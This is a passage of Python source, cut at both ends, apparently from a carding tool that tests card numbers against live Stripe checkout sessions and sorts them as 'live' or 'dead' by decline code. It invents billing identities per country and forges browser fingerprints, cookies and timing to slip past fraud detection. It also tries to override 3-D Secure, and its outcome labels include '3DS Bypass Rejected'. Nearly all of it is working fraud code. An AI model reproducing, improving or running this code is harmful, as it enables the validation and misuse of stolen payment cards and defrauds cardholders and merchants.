           ["Wang", "Li", "Zhang", "Liu", "Chen", "Yang", "Huang", "Zhao"]),
    "ar": (["Mohammed", "Fatima", "Ahmed", "Aisha", "Omar", "Layla", "Khalid", "Noor"],
           ["Al Farsi", "Hassan", "Ibrahim", "Al Nasser", "Saleh", "Mansour", "Rahman", "Khalil"]),
    "hi": (["Aarav", "Priya", "Vivaan", "Ananya", "Rohan", "Ishita", "Karan", "Neha"],
           ["Sharma", "Verma", "Patel", "Reddy", "Nair", "Iyer", "Gupta", "Mehta"]),
    "sv": (["Erik", "Anna", "Lars", "Emma", "Johan", "Elin", "Oskar", "Sara"],
           ["Andersson", "Johansson", "Karlsson", "Nilsson", "Eriksson", "Larsson", "Olsson", "Persson"]),
    "nb": (["Jakob", "Emilie", "Mathias", "Ida", "Henrik", "Thea", "Sander", "Nora"],
           ["Hansen", "Johansen", "Olsen", "Larsen", "Andersen", "Pedersen", "Nilsen", "Berg"]),
    "da": (["Frederik", "Freja", "Emil", "Ida", "Mads", "Clara", "Rasmus", "Sofie"],
           ["Nielsen", "Jensen", "Hansen", "Pedersen", "Andersen", "Christensen", "Larsen", "Sorensen"]),
    "fi": (["Elias", "Aino", "Onni", "Emilia", "Vaino", "Sofia", "Leevi", "Helmi"],
           ["Korhonen", "Virtanen", "Makinen", "Nieminen", "Makela", "Hamalainen", "Laine", "Heikkinen"]),
    "el": (["Giorgos", "Maria", "Nikos", "Eleni", "Kostas", "Sofia", "Dimitris", "Katerina"],
           ["Papadopoulos", "Nikolaou", "Georgiou", "Dimitriou", "Vasileiou", "Antoniou", "Pappas", "Oikonomou"]),
    "he": (["Noam", "Tamar", "Eitan", "Yael", "Ariel", "Maya", "Itai", "Shira"],
           ["Cohen", "Levi", "Mizrahi", "Peretz", "Biton", "Dahan", "Avraham", "Friedman"]),
    "uk": (["Oleksandr", "Oksana", "Andrii", "Kateryna", "Bohdan", "Iryna", "Taras", "Sofiia"],
           ["Shevchenko", "Kovalenko", "Bondarenko", "Tkachenko", "Kravchenko", "Melnyk", "Boyko", "Lysenko"]),
    "sr": (["Marko", "Ana", "Nikola", "Milica", "Luka", "Jovana", "Stefan", "Teodora"],
           ["Jovanovic", "Petrovic", "Nikolic", "Markovic", "Djordjevic", "Stojanovic", "Ilic", "Pavlovic"]),
    "bg": (["Georgi", "Maria", "Ivan", "Elena", "Dimitar", "Viktoria", "Petar", "Sofia"],
           ["Ivanov", "Petrov", "Georgiev", "Dimitrov", "Nikolov", "Stoyanov", "Todorov", "Kolev"]),
    "hr": (["Ivan", "Ana", "Marko", "Marija", "Luka", "Petra", "Matej", "Lucija"],
           ["Horvat", "Kovac", "Babic", "Maric", "Novak", "Juric", "Knezevic", "Vukovic"]),
    "sk": (["Jakub", "Natalia", "Martin", "Katarina", "Peter", "Lucia", "Tomas", "Simona"],
           ["Horvath", "Kovac", "Varga", "Toth", "Nagy", "Balaz", "Sabo", "Molnar"]),
    "lt": (["Lukas", "Emilija", "Jonas", "Austeja", "Mantas", "Gabija", "Darius", "Ieva"],
           ["Kazlauskas", "Jankauskas", "Petrauskas", "Stankevicius", "Vasiliauskas", "Zukauskas"]),
    "lv": (["Janis", "Anna", "Martins", "Elina", "Rihards", "Laura", "Arturs", "Liga"],
           ["Berzins", "Kalnins", "Ozols", "Jansons", "Liepa", "Krasovska"]),
    "et": (["Markus", "Liisa", "Jaan", "Kadi", "Mart", "Triin", "Kristjan", "Anu"],
           ["Tamm", "Saar", "Sepp", "Kask", "Magi", "Rebane"]),
    "sq": (["Arben", "Elira", "Besnik", "Anisa", "Dritan", "Klea", "Erion", "Enxhi"],
           ["Hoxha", "Shehu", "Dervishi", "Kola", "Gashi", "Bardhi"]),
    "ka": (["Giorgi", "Nino", "Levan", "Tamar", "Irakli", "Mariam", "Dato", "Ana"],
           ["Beridze", "Kapanadze", "Gelashvili", "Maisuradze", "Chkheidze"]),
    "hy": (["Hayk", "Ani", "Aram", "Lilit", "Tigran", "Mariam", "Vahan", "Nare"],
           ["Harutyunyan", "Grigoryan", "Sargsyan", "Hakobyan", "Petrosyan", "Avetisyan"]),
    "az": (["Ali", "Leyla", "Rashad", "Aysel", "Elvin", "Nigar", "Tural", "Zeynep"],
           ["Mammadov", "Aliyev", "Huseynov", "Hasanov", "Ismayilov", "Quliyev"]),
    "ms": (["Amir", "Nurul", "Hafiz", "Siti", "Aiman", "Farah", "Iskandar", "Aisyah"],
           ["Abdullah", "Rahman", "Ismail", "Yusof", "Hamid", "Zainal"]),
    "th": (["Somchai", "Siriporn", "Nattapong", "Kanya", "Anan", "Pimchanok", "Kittisak", "Malee"],
           ["Srisuk", "Chaiyaporn", "Wongthong", "Rattanakorn", "Suwan", "Kittikul"]),
    "vi": (["Minh", "Linh", "Duc", "Huong", "Quang", "Thao", "Tuan", "Mai"],
           ["Nguyen", "Tran", "Le", "Pham", "Hoang", "Vo", "Dang", "Bui"]),
    "id": (["Budi", "Siti", "Agus", "Dewi", "Rizky", "Putri", "Fajar", "Ayu"],
           ["Santoso", "Wijaya", "Kusuma", "Halim", "Setiawan", "Pratama"]),
}


def _pick_name(iso2):
    lang = _BROWSER_LANGS.get(iso2, "en-US").split("-")[0]
    if iso2 in ("IN", "PK", "BD", "NP", "LK"):
        lang = "hi"
    elif iso2 == "AD":
        lang = "es"
    elif iso2 == "BY":
        lang = "ru"
    elif iso2 == "XK":
        lang = "sq"
    firsts, lasts = _NAME_POOLS.get(lang, _NAME_POOLS["en"])
    return random.choice(firsts), random.choice(lasts)


# ── Response Classification ──────────────────────────────────────────────────

LIVE_PATTERNS = {
    "insufficient_funds": "Insufficient Funds",
    "card has insufficient funds": "Insufficient Funds",
    "INSUFFICIENT_FUNDS": "Insufficient Funds",
    "incorrect_cvc": "Incorrect CVC",
    "security code is incorrect": "Incorrect CVC",
    "INVALID SECURITY CODE": "Incorrect CVC",
    # AVS failures — the issuer answered, so the card is network-alive
    "incorrect_zip": "Incorrect ZIP",
    "postal code is incorrect": "Incorrect ZIP",
    "incorrect_address": "Address Mismatch",
}

DEAD_PATTERNS = {
    "generic_decline": "Generic Decline",
    "card_declined": "Card Declined",
    "your card was declined": "Card Declined",
    "card_decline_rate_limit_exceeded": "Rate Limited",
    "do_not_honor": "Do Not Honor",
    "do_not_try_again": "Do Not Try Again",
    "permanently_declined": "Permanently Declined",
    "card_velocity_exceeded": "Card Velocity Exceeded",
    "charge_exceeds_source_limit": "Source Limit Exceeded",
    "incorrect_pin": "Incorrect PIN",
    "no_such_issuer": "No Such Issuer",
    "account_closed": "Account Closed",
    "authentication_required": "Authentication Required",
    "invalid_charge_amount": "Invalid Charge Amount",
    "card_not_supported": "Card Not Supported",
    "fraudulent": "Fraudulent",
    "stolen_card": "Stolen Card",
    "lost_card": "Lost Card",
    "pickup_card": "Pickup Card",
    "expired_card": "Expired Card",
    "Your card has expired": "Expired Card",
    "incorrect_number": "Incorrect Number",
    "Your card number is incorrect": "Incorrect Number",
    "invalid_cvc": "Invalid CVC",
    "invalid_account": "Invalid Account",
    "Invalid account": "Invalid Account",
    "invalid_expiry_month": "Invalid Expiry Month",
    "invalid_expiry_year": "Invalid Expiry Year",
    "expiration year is invalid": "Invalid Expiry Year",
    "expiration month is invalid": "Invalid Expiry Month",
    "card is not supported": "Card Not Supported",
    "processing_error": "Processing Error",
    "intent_confirmation_challenge": "Confirmation Challenge",
    "setup_intent_authentication_failure": "Auth Failure",
    "payment_intent_authentication_failure": "3DS Auth Failed",
    "authentication_failure": "3DS Auth Failed",
    "failed authentication": "Auth Failure",
    "challenge_required": "3DS Challenge Required",
    "authentication_challenge": "OTP Required",
    "verification_url": "HCAPTCHA Required",
    "3ds 2.0 not supported": "3DS Not Supported",
    "unable to bypass 3ds2": "3DS Bypass Rejected",
    "unable to bypass": "3DS Bypass Rejected",
    "location isn't recognized": "Address Required (Tax)",
    "testmode_charges_only": "Testmode Only",
    "api_key_expired": "API Key Expired",
    "status of canceled": "Session Voided",
    "computed invoice amount does not match": "Invoice amount mismatch",
    "transaction_not_allowed": "Transaction Not Allowed",
    "restricted_card": "Restricted Card",
    "not_permitted": "Not Permitted",
    "currency_not_supported": "Currency Not Supported",
    "try_again_later": "Try Again Later",
    "call_issuer": "Call Issuer",
    "merchant_blacklist": "Merchant Blacklist",
    "security_violation": "Security Violation",
    "service_not_allowed": "Service Not Allowed",
    "approve_with_id": "Approve With ID",
    "issuer_not_available": "Issuer Not Available",
    "withdrawal_count_limit_exceeded": "Withdrawal Limit",
    "reenter_transaction": "Reenter Transaction",
    "no_action_taken": "No Action Taken",
    "revocation_of_all_authorizations": "Revocation",
    "live_mode_test_card": "Test Card",
    "refer_to_issuer": "Refer To Issuer",
}


def _classify(raw, live=True):
    if not raw:
        return {"status": "dead", "msg": "Empty response"}
    low = raw.lower()
    if live:
        for pat, label in LIVE_PATTERNS.items():
            if pat.lower() in low:
                return {"status": "live", "msg": label}
    # `code` can be generic (card_declined) while `decline_code` carries the
    # specific issuer/Radar reason (fraudulent). Look that field up directly
    # before the ordered substring pass; all mappings/order stay unchanged.
    m = re.search(
        r'(?<![A-Za-z0-9_])["\']?decline_code["\']?\s*[:=]\s*["\']?'
        r'([A-Za-z0-9_]+)',
        raw, re.I,
    )
    if m:
        reason = m.group(1).lower()
        for pat, label in DEAD_PATTERNS.items():
            if pat.lower() == reason:
                return {"status": "dead", "msg": label}
    for pat, label in DEAD_PATTERNS.items():
        if pat.lower() in low:
            return {"status": "dead", "msg": label}
    return None


def _extract_error(j):
    if isinstance(j, dict):
        err = j.get("error", {})
        if isinstance(err, dict):
            msg = err.get("message")
            if msg:
                return msg
        pi = j.get("payment_intent", {})
        if isinstance(pi, dict):
            lpe = pi.get("last_payment_error", {})
            if isinstance(lpe, dict):
                if lpe.get("message"):
                    return lpe["message"]
                if lpe.get("decline_code"):
                    return lpe["decline_code"]
                if lpe.get("code"):
                    return lpe["code"]
        lpe2 = j.get("last_payment_error", {})
        if isinstance(lpe2, dict):
            if lpe2.get("message"):
                return lpe2["message"]
            if lpe2.get("decline_code"):
                return lpe2["decline_code"]
            if lpe2.get("code"):
                return lpe2["code"]
        if isinstance(err, dict):
            return err.get("decline_code") or err.get("code") or "Payment Failed"
    return "Payment Failed"


# ── Browser fingerprint ──────────────────────────────────────────────────────
#
# One Fingerprint is built per card and threaded through every request of that
# card (PM create, init, confirm, 3DS bypass, PI polls) so UA, sec-ch-ua,
# language, timezone, screen metrics and the __stripe_* cookie triple never
# contradict each other. Values are always derived from the card's country.

@dataclass
class Fingerprint:
    ua: str
    platform: str
    ch_platform: str
    mobile: bool
    screen_w: int
    screen_h: int
    dpr: float
    cores: int
    mem: int
    lang: str
    accept_language: str
    tz: str
    tz_offset: str
    zone: str
    guid: str
    muid: str
    sid: str
    stripe_js_id: str
    page_loaded: float


def _accept_language(lang: str) -> str:
    base = lang.split("-")[0]
    if lang == "en-US":
        return "en-US,en;q=0.9"
    return f"{lang},{base};q=0.9,en-US;q=0.8,en;q=0.7"


def _egress_country(proxy=None, ttl=900):
    """Country of the egress IP (cached), so browserTZ/lang match the IP.

    The DS can cross-check `browserTZ` against the connection geo; keeping it
    tied to the BIN country when the proxy exits elsewhere is a lie the DS can
    see. Silent fallback: empty string on any failure.
    """
    if os.environ.get("STRIPE_EGRESS_TZ", "1") == "0":
        return ""
    key = proxy or "direct"
    now = time.time()
    with _EGRESS_LOCK:
        hit = _EGRESS_CACHE.get(key)
        if hit and now - hit[0] < ttl:
            return hit[1]
    cc = ""
    try:
        kw = {"timeout": 2.5,
              "headers": {"User-Agent": "Mozilla/5.0"}}
        if proxy:
            kw["proxies"] = {"http": proxy, "https": proxy}
        # HTTPS on ip-api 403s without a paid key/UA; plain HTTP answers.
        r = requests.get("http://ip-api.com/json/?fields=countryCode", **kw)
        cc = str((r.json() or {}).get("countryCode") or "").upper()
        if not re.fullmatch(r"[A-Z]{2}", cc):
            cc = ""
    except Exception:
        cc = ""
    with _EGRESS_LOCK:
        _EGRESS_CACHE[key] = (now, cc)
    _dbg("egress.geo", proxy=bool(proxy), cc=cc)
    return cc


def _tz_offset(zone, fallback="300"):
    """`new Date().getTimezoneOffset()` for an IANA zone, at the current date.

    The real client sends this exact signed value (IST = -330, EST = 300);
    a country->minutes map with the wrong sign is a DS-visible fingerprint
    defect.
    """
    try:
        off = datetime.now(ZoneInfo(zone)).utcoffset()
        if off is None:
            return fallback
        return str(int(-off.total_seconds() // 60))
    except Exception:
        return fallback


def build_fingerprint(iso2: str, proxy: str | None = None) -> Fingerprint:
    iso2 = re.sub(r"[^A-Z]", "", (iso2 or "US").upper())
    if len(iso2) != 2:
        iso2 = "US"
    ua, platform, mobile, ch_platform, (w, h), dpr, cores, mem = random.choice(_DEVICE_PROFILES)
    forced = os.environ.get("STRIPE_DEVICE")
    if forced:
        try:
            ua, platform, mobile, ch_platform, (w, h), dpr, cores, mem = \
                _DEVICE_PROFILES[int(forced) % len(_DEVICE_PROFILES)]
        except (ValueError, IndexError):
            pass
    lang = _BROWSER_LANGS.get(iso2, "en-US")
    zone = _BROWSER_ZONE.get(iso2, "America/New_York")
    tz = _tz_offset(zone, _BROWSER_TZ.get(iso2, "300"))
    return Fingerprint(
        ua=ua,
        platform=platform,
        ch_platform=ch_platform,
        mobile=mobile,
        screen_w=w,
        screen_h=h,
        dpr=dpr,
        cores=cores,
        mem=mem,
        lang=lang,
        accept_language=_accept_language(lang),
        tz=tz,
        tz_offset=tz,
        zone=zone,
        guid=proxy_device_id(proxy, "guid"),
        muid=proxy_device_id(proxy, "muid"),
        sid=proxy_device_id(proxy, "sid"),
        stripe_js_id=_uuidv4(),
        page_loaded=time.time(),
    )


def _fp_payload(fp: Fingerprint) -> dict:
    """JSON-safe fingerprint subset (hCaptcha solve links carry it)."""
    return {
        "ua": fp.ua,
        "lang": fp.lang,
        "accept_language": fp.accept_language,
        "tz": fp.tz,
        "zone": fp.zone,
        "cookies": _stripe_cookie(fp),
        "screen_w": fp.screen_w,
        "screen_h": fp.screen_h,
        "color_depth": _COLOR_DEPTH,
    }


def _stripe_cookie(fp: Fingerprint) -> str:
    machine = hashlib.md5(fp.muid.encode()).hexdigest()
    orig_props = (
        "%7B%22referrer%22%3A%22%22%2C%22sid%22%3A%22"
        + fp.sid
        + "%22%2C%22url%22%3A%22https%3A%2F%2Fcheckout.stripe.com%2F%22%7D"
    )
    return "; ".join([
        f"__stripe_mid={fp.muid}",
        f"__stripe_sid={fp.sid}",
        f"__stripe_orig_props={orig_props}",
        f"machine_identifier={machine}",
        f"private_machine_identifier={machine}",
        "cookie_permission=granted",
    ])


# ── Session Builder ──────────────────────────────────────────────────────────

class _CffiSession(cffi_requests.Session if HAVE_CURL_CFFI else object):
    """curl_cffi session that also accepts a requests-style `.proxies` dict."""

    def __init__(self, proxy=None):
        super().__init__(impersonate=_CFFI_IMPERSONATE)
        self.verify = VERIFY_TLS
        if proxy:
            self.proxies = {"http": proxy, "https": proxy}


def _build_session(proxy=None, fp: Fingerprint | None = None):
    _dbg("session.build", proxy=proxy, ua=(fp.ua if fp else None), cffi=HAVE_CURL_CFFI)
    if HAVE_CURL_CFFI:
        s = _CffiSession(proxy)
    else:
        s = requests.Session()
        s.mount("https://", _TLSAdapter())
        s.verify = VERIFY_TLS
        if proxy:
            s.proxies = {"http": proxy, "https": proxy}
    # Header order/content is shared across transports: a divergent fallback
    # UA/cookie set is exactly what a fingerprint check would notice.
    s.headers.update({
        "User-Agent": (fp.ua if fp else _ua()),
        "Accept-Language": (fp.accept_language if fp else "en-US,en;q=0.9"),
    })
    if fp:
        s.headers["Cookie"] = _stripe_cookie(fp)
    return s


def _stripe_headers(fp: Fingerprint | None = None, *, ua_str: str = "", referer: str = "https://checkout.stripe.com/"):
    """Full Chrome request header set, ordered like the real client."""
    ua_str = ua_str or (fp.ua if fp else _ua())
    lang = fp.accept_language if fp else "en-US,en;q=0.9"
    headers = {
        "Accept": "application/json",
        "Accept-Encoding": "gzip, deflate, br, zstd",
        "Accept-Language": lang,
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://checkout.stripe.com",
        "Priority": "u=1, i",
        "Referer": referer,
        "User-Agent": ua_str,
        "sec-ch-ua": _SEC_CH_UA,
        "sec-ch-ua-mobile": "?1" if (fp and fp.mobile) else "?0",
        "sec-ch-ua-platform": fp.ch_platform if fp else '"Windows"',
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-site",
    }
    if fp:
        headers["Cookie"] = _stripe_cookie(fp)
    return headers


# ── Amount Extraction ────────────────────────────────────────────────────────

def _amount_from_init(init):
    # The SPA reads total_summary.due for non-setup sessions — mirror it.
    ts = init.get("total_summary")
    if isinstance(ts, dict) and ts.get("due") is not None:
        try:
            return int(ts["due"])
        except (ValueError, TypeError):
            pass

    if init.get("expected_amount") is not None:
        try:
            return int(init["expected_amount"])
        except (ValueError, TypeError):
            pass

    inv = init.get("invoice")
    if isinstance(inv, dict):
        if "amount_due" in inv:
            return int(inv["amount_due"] or 0)
        if "amount_remaining" in inv:
            return int(inv["amount_remaining"] or 0)
        if inv.get("total"):
            return int(inv["total"])
        lines = (inv.get("lines") or {}).get("data") or []
        if not isinstance(lines, list):
            lines = []
        total = sum(int(ln.get("amount", 0)) for ln in lines if isinstance(ln, dict))
        if total > 0:
            return total

    lig = init.get("line_item_group")
    if isinstance(lig, dict):
        if lig.get("total"):
            return int(lig["total"])
        items = lig.get("line_items", [])
        if items and isinstance(items[0], dict) and items[0].get("total"):
            return int(items[0]["total"])

    if init.get("total") is not None:
        try:
            return int(init["total"])
        except (ValueError, TypeError):
            pass

    return 0


def _apply_displayed_totals(confirm_data, init):
    """Mirror the SPA's `last_displayed_line_item_group_details[...]` block.

    Only emitted when the session carries the dict-shaped minorUnits fields the
    hosted SPA reads; sessions whose line item group uses plain ints skip it.
    """
    lig = init.get("line_item_group")
    if not isinstance(lig, dict):
        return
    def _minor(container, key):
        v = (container or {}).get(key)
        if isinstance(v, dict) and v.get("minorUnitsAmount") is not None:
            return str(int(v["minorUnitsAmount"]))
        return None
    details = {
        "subtotal": _minor(lig, "subtotal"),
        "total_exclusive_tax": _minor(lig, "taxExclusive"),
        "total_inclusive_tax": _minor(lig, "taxInclusive"),
        "total_discount_amount": _minor(lig, "discount"),
        "shipping_rate_amount": _minor(lig, "shippingRate"),
    }
    if all(v is not None for v in details.values()):
        for k, v in details.items():
            confirm_data[f"last_displayed_line_item_group_details[{k}]"] = v


def _init_is_success(j):
    if "error" in j:
        return False
    return "currency" in j or "line_item_group" in j or "invoice" in j or "account_settings" in j


# ── grab_session ─────────────────────────────────────────────────────────────

def _init_form(pk, fp: Fingerprint) -> dict:
    """The `/payment_pages/{cs}/init` form, identical at every call site."""
    return {
        "key": pk,
        "eid": "NA",
        "browser_locale": fp.lang,
        "browser_timezone": fp.zone,
        "redirect_type": "stripe_js",
    }


def grab_session(checkout_url, proxy=None, fp: Fingerprint | None = None):
    m = re.search(r"(cs_live_[a-zA-Z0-9]+)", checkout_url)
    if not m:
        return {"error": "Could not extract cs_live from URL"}
    cs = m.group(1)
    _dbg("session.start", cs=cs, proxy=bool(proxy))

    fp = fp or build_fingerprint("US", proxy)

    pk = ""
    if "#" in checkout_url:
        hash_raw = checkout_url.split("#", 1)[1]
        try:
            hash_decoded = unquote(hash_raw)
            b64 = base64.b64decode(hash_decoded)
            xored = "".join(chr(b ^ 5) for b in b64)
            pk_data = json.loads(xored)
            if isinstance(pk_data, dict) and pk_data.get("apiKey"):
                pk = pk_data["apiKey"]
        except Exception:
            pass

    sess = _build_session(proxy, fp)
    ua_str = fp.ua

    if not pk:
        try:
            page = sess.get(checkout_url, timeout=30).text
            pm = re.search(r"pk_live_[a-zA-Z0-9]+", page)
            if pm:
                pk = pm.group(0)
            else:
                return {"error": "Could not extract pk_live"}
        except Exception as e:
            return {"error": f"Request failed: {e}"}

    headers = _stripe_headers(fp, ua_str=ua_str)
    try:
        _dbg("session.init.post", cs=cs)
        r = sess.post(
            f"https://api.stripe.com/v1/payment_pages/{cs}/init",
            data=_init_form(pk, fp),
            headers=headers,
            timeout=30,
        )
        init = r.json()
    except Exception as e:
        return {"error": f"Init request failed: {e}"}
    _dump("init_request", json.dumps({
        "url": f"https://api.stripe.com/v1/payment_pages/{cs}/init",
        "data": {
            "key": pk,
            "eid": "NA",
            "browser_locale": fp.lang,
            "browser_timezone": fp.zone,
            "redirect_type": "stripe_js",
        },
    }, indent=2))
    _dump("init_response", getattr(r, "text", "") or "")
    _dbg("session.init.answer", status=getattr(r, "status_code", 0),
         error=init.get("error") if isinstance(init, dict) else None,
         amount=_amount_from_init(init) if isinstance(init, dict) else None,
         product=str(init.get("product") or "")[:40] if isinstance(init, dict) else None)

    if not isinstance(init, dict):
        return {"error": "Session init failed (invalid JSON)"}

    if "error" in init:
        em = init["error"]
        msg = em.get("message", json.dumps(em)) if isinstance(em, dict) else str(em)
        return {"error": msg}

    if not _init_is_success(init):
        return {"error": init.get("message", "Session init failed (unrecognized payload)")}

    amount = _amount_from_init(init)

    product = "Unknown"
    try:
        product = init["invoice"]["lines"]["data"][0]["price"]["product"]["name"]
    except (KeyError, IndexError, TypeError):
        try:
            product = init["line_item_group"]["line_items"][0]["name"]
        except (KeyError, IndexError, TypeError):
            try:
                product = init["product"]["name"]
            except (KeyError, TypeError):
                pass

    email = init.get("customer_email") or ""
    if not email:
        cust = init.get("customer")
        if isinstance(cust, dict):
            email = cust.get("email", "")

    # stamp fetch time so charge() can tell how fresh init_checksum is
    init["_init_ts"] = time.time()

    return {
        "pk": pk,
        "cs": cs,
        "amount": amount,
        "currency": (init.get("currency") or "USD").upper(),
        "merchant": (init.get("account_settings") or {}).get("display_name", "Unknown"),
        "product": product,
        "email": email,
        "success_url": init.get("success_url", ""),
        "init": init,
    }


# ── charge ───────────────────────────────────────────────────────────────────

# Module-level default confirm lock: each /confirm rotates init_checksum on
# Stripe's side, so concurrent confirms off the same snapshot must be serialized
# or the loser's checksum rejection reads as a bogus "js_checksum drift".
# process_card passes a per-run lock; this is only the standalone-call fallback.
_CONFIRM_LOCK = threading.Lock()


def charge(cc, mm, yy, cvv, pk, cs, init, proxy=None, bin_country_code="US", fp: Fingerprint | None = None, confirm_lock: threading.Lock | None = None):
    raw_bcc = re.sub(r"[^A-Z]", "", (bin_country_code or "").upper())
    bin_resolved = len(raw_bcc) == 2
    bin_country_code = raw_bcc if bin_resolved else "US"

    checkout_currency = (init.get("currency") or "").upper()
    # INR adaptive pricing: only force IN billing when the BIN country is unknown
    billing_iso = bin_country_code if bin_resolved else ("IN" if checkout_currency == "INR" else "US")
    addr, billing_country = _pick_billing(billing_iso)
    fname, lname = _pick_name(billing_country)
    phone = _phone_e164(billing_country)
    domain = _email_domain(billing_country)
    email = f"{fname.lower()}.{lname.lower()}{random.randint(1000, 9999)}@{domain}"

    if init.get("customer_email"):
        email = init["customer_email"]

    fp = fp or build_fingerprint(billing_country, proxy)
    sess = _build_session(proxy, fp)
    ua_str = fp.ua
    headers = _stripe_headers(fp, ua_str=ua_str)

    checksum = init.get("init_checksum", "")

    guid, muid, sid = fp.guid, fp.muid, fp.sid

    # ponytail: always send the full billing address — merchants with automatic
    # tax enabled decline every card with "customer's location isn't recognized"
    # when country-only is sent. Phone is included for the same reason; the
    # over-send fingerprint nuance loses to hard declines (Ollama, 2026-09-19).
    pm_data = {
        "type": "card",
        "card[number]": cc,
        "card[cvc]": cvv,
        "card[exp_month]": mm,
        "card[exp_year]": yy,
        "billing_details[name]": f"{fname} {lname}",
        "billing_details[email]": email,
        "billing_details[phone]": phone,
        "billing_details[address][country]": billing_country,
        "billing_details[address][line1]": addr[0],
        "billing_details[address][city]": addr[1],
        "billing_details[address][state]": addr[2],
        "billing_details[address][postal_code]": addr[3],
        "guid": guid,
        "muid": muid,
        "sid": sid,
        "key": pk,
        "payment_user_agent": f"stripe.js/{_JS_BUILD}; stripe-js-v3/{_JS_BUILD}; checkout",
        "time_on_page": str(int((time.time() - fp.page_loaded) * 1000) + random.randint(2500, 9000)),
        # hosted SPA: referrer is the checkout origin, not the merchant site
        "referrer": "https://checkout.stripe.com",
    }
    # checkout_passive_captcha: no solver is wired, so we deliberately do not
    # send an empty radar_options[hcaptcha_token] — the API rejects it as
    # "cannot unset". A solver integration would add it here.
    # card PM create carries NO client_attribution_metadata in the current build

    time.sleep(random.uniform(0.5, 1.5))

    try:
        _dbg("pm.post", card=cc[-4:], email=email, country=billing_country)
        _dump("pm_request", json.dumps(pm_data, indent=2))
        r = sess.post("https://api.stripe.com/v1/payment_methods", data=pm_data, headers=headers, timeout=30)
        raw_pm = r.text
        pm = r.json()
    except Exception as e:
        return {"status": "error", "msg": f"PM request failed: {e}"}
    _dump("pm_response", raw_pm or "")
    _dbg("pm.answer", status=getattr(r, "status_code", 0), id=pm.get("id") if isinstance(pm, dict) else None,
         error=(pm.get("error") if isinstance(pm, dict) else None))

    if "id" not in (pm or {}) and "integration surface is unsupported" in ((pm or {}).get("error", {}).get("message", "") if isinstance(pm, dict) else "").lower():
        try:
            r = sess.post("https://api.stripe.com/v1/payment_methods", data=pm_data, headers=headers, timeout=30)
            raw_pm = r.text
            pm = r.json()
        except Exception as e:
            return {"status": "error", "msg": f"PM request failed: {e}"}

    if not pm or "id" not in pm:
        msg = (pm.get("error", {}) or {}).get("message", "PM creation failed") if isinstance(pm, dict) else "PM creation failed"
        # Merchant-side rejections — the session/site is broken, not the card.
        pm_code = ""
        if isinstance(pm, dict):
            pm_err = pm.get("error") or {}
            if isinstance(pm_err, dict):
                pm_code = str(pm_err.get("code") or pm_err.get("decline_code") or "").lower()
        if pm_code in ("card_not_supported", "testmode_charges_only", "api_key_expired", "account_closed"):
            return {"status": "site_dead", "msg": msg}
        res = _classify(raw_pm, live=False)
        return res if res else {"status": "dead", "msg": msg}

    pm_id = pm["id"]

    time.sleep(random.uniform(0.5, 1.5))

    # Re-fetch init only when the checksum is stale (>120s old or missing).
    init_ts = init.get("_init_ts") or 0
    if not checksum or (time.time() - float(init_ts)) >= 120:
        try:
            ref_r = sess.post(
                f"https://api.stripe.com/v1/payment_pages/{cs}/init",
                data=_init_form(pk, fp),
                headers=headers,
                timeout=30,
            )
            ref = ref_r.json()
            if isinstance(ref, dict) and not ref.get("error") and ref.get("init_checksum"):
                init = ref
                init["_init_ts"] = time.time()
                checksum = ref["init_checksum"]
            else:
                logger.warning("init re-fetch returned unusable payload: %s", str(ref)[:200])
                return {"status": "site_dead", "msg": "Init refresh failed"}
        except Exception as e:
            logger.warning("init re-fetch failed: %s", e)
            return {"status": "site_dead", "msg": "Init refresh failed"}

    amount = _amount_from_init(init)

    # SPA confirm schema (current build): no eid/version/init_checksum/
    # js_checksum/referrer — rv_timestamp is REQUIRED and server-verifiable,
    # return_url replaces referrer, recurring sessions add expected_amount_on_bca.
    confirm_data = {
        "payment_method": pm_id,
        "expected_amount": str(amount),
        "expected_payment_method_type": "card",
        "rv_timestamp": rv_timestamp(),
        "guid": guid,
        "muid": muid,
        "sid": sid,
        "key": pk,
    }

    # recurring: expected amount on the billing-cycle anchor (total_summary.due)
    if (init.get("mode") or "") == "subscription":
        confirm_data["expected_amount_on_bca"] = str(amount)

    # displayed-totals integrity block, only when the session has line item groups
    _apply_displayed_totals(confirm_data, init)

    # The SPA only accepts terms when the session requires it
    cc_cfg = init.get("consent_collection") or {}
    if isinstance(cc_cfg, dict) and cc_cfg.get("terms_of_service") == "required":
        confirm_data["consent[terms_of_service]"] = "accepted"

    # The session config sets `payment_method_options.card.request_three_d_secure`
    # (OpenCode: "challenge", i.e. N is a hard auth failure). Test whether a
    # per-confirm override is honoured by the payment page endpoint.
    _t3ds_mode = os.environ.get("STRIPE_3DS_MODE")
    if _t3ds_mode:
        confirm_data["payment_method_options[card][request_three_d_secure]"] = _t3ds_mode

    success_url = init.get("success_url") or ""
    if success_url:
        confirm_data["return_url"] = success_url

    confirm_data["client_attribution_metadata[checkout_session_id]"] = cs
    confirm_data["client_attribution_metadata[merchant_integration_source]"] = "checkout"
    confirm_data["client_attribution_metadata[merchant_integration_version]"] = "hosted_checkout"
    # client_session_id is the per-page-load stripeJsId (uuid v4), NOT the cs id
    confirm_data["client_attribution_metadata[client_session_id]"] = fp.stripe_js_id
    if init.get("config_id"):
        confirm_data["client_attribution_metadata[checkout_config_id]"] = init["config_id"]
    if init.get("payment_method_selection_flow"):
        confirm_data["client_attribution_metadata[payment_method_selection_flow]"] = init["payment_method_selection_flow"]

    # Lock covers ONLY the confirm POST through the checksum extraction/rejection
    # check: Stripe rotates init_checksum on every /confirm, so two workers
    # confirming off the same snapshot would race and the loser's rejection
    # would be misread as "js_checksum drift". PM creation and the sleeps stay
    # outside the lock.
    lock = confirm_lock or _CONFIRM_LOCK
    _dbg("confirm.post", cs=cs, pm=pm_id, amount=amount, checksum=bool(checksum))
    with lock:
        for attempt in range(2):
            _dump("confirm_request", json.dumps(confirm_data, indent=2))
            try:
                r = sess.post(f"https://api.stripe.com/v1/payment_pages/{cs}/confirm", data=confirm_data, headers=headers, timeout=30)
                raw_confirm = r.text
                cj = r.json()
            except Exception as e:
                return {"status": "error", "msg": f"Confirm request failed: {e}"}
            _dump("confirm_response", raw_confirm or "")
            _dbg("confirm.answer", status=getattr(r, "status_code", 0),
                 state=(cj or {}).get("status") if isinstance(cj, dict) else None,
                 error=(cj or {}).get("error") if isinstance(cj, dict) else None,
                 next_action=((cj or {}).get("next_action") or {}).get("type") if isinstance(cj, dict) else None,
                 bytes=len(raw_confirm or ""))

            if not isinstance(cj, dict):
